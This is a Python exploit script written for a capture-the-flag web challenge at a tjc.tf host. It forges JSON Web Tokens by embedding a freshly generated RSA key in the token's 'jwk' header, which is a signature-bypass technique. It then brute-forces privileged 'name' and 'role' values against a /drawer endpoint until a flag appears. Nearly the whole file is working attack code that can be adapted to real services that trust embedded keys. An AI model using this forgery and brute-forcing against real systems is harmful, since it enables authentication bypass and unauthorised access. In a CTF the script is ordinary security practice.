#!/usr/bin/env python3
"""Maybe /drawer checks 'name' field, not role."""
import base64, json, subprocess, sys
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pn = priv.public_key().public_numbers()
n_b64 = base64.urlsafe_b64encode(pn.n.to_bytes((pn.n.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
e_b64 = base64.urlsafe_b64encode(pn.e.to_bytes(3, 'big')).rstrip(b'=').decode()
jwk = {'kty':'RSA','kid':'front-desk-2026','use':'sig','alg':'RS256','n':n_b64,'e':e_b64}

URL = sys.argv[1] if len(sys.argv) > 1 else 'https://paper-trail-d6fc0e93998cc49e.tjc.tf'

def make(payload):
    h = {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk}
    h_b64 = b64url(h); p_b64 = b64url(payload)
    sig = priv.sign(f'{h_b64}.{p_b64}'.encode(), padding.PKCS1v15(), hashes.SHA256())
    return f'{h_b64}.{p_b64}.{base64.urlsafe_b64encode(sig).rstrip(b"=").decode()}'

def test(payload, label):
    token = make(payload)
    r = subprocess.run(['curl','-sL','-m','8','-w','\n%{http_code}', f'{URL}/drawer','-A','Mozilla/5.0','-b',f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=12)
    body, _, code = r.stdout.rpartition('\n')
    if 'tjctf{' in body: print(f'[{label}] *** FLAG ***\n{body[:2000]}'); return True
    if code != '403' and code != '401':
        print(f'[{label}] {code} NEW: {body[:300]}')
    return False

base = {"iss":"paper-trail-office","aud":"paper-trail-visitors","sub":"X","name":"Alex",
        "role":"visitor","iat":1779007434,"nbf":1779007434,"exp":1799999999}

# Maybe name field is checked
names = ['admin','administrator','vault','keeper','vault-keeper','staff','clerk',
         'manager','owner','root','superuser','samuel','andrew','tjcsec',
         'below the line','below_the_line','painted-line','below-line',
         'kid-vault','vault-officer','records-officer',
         'sublevel-7-clerk','intake-clerk','vault-master']
print('== name brute ==')
for n in names:
    p = dict(base); p['name'] = n
    if test(p, f'name={n}'): sys.exit(0)

# Maybe name=admin AND role=visitor passes
print('\n== name=admin role=visitor ==')
p = dict(base); p['name']='admin'; p['role']='visitor'
if test(p, 'name=admin'): sys.exit(0)

# Maybe COMBINED name+role
print('\n== combined ==')
for n, r in [('admin','admin'),('admin','visitor'),('admin','staff'),
             ('vault-keeper','vault-keeper'),('staff','staff'),
             ('keeper','keeper'),('vault','vault')]:
    p = dict(base); p['name']=n; p['role']=r
    if test(p, f'name={n} role={r}'): sys.exit(0)
print('done')
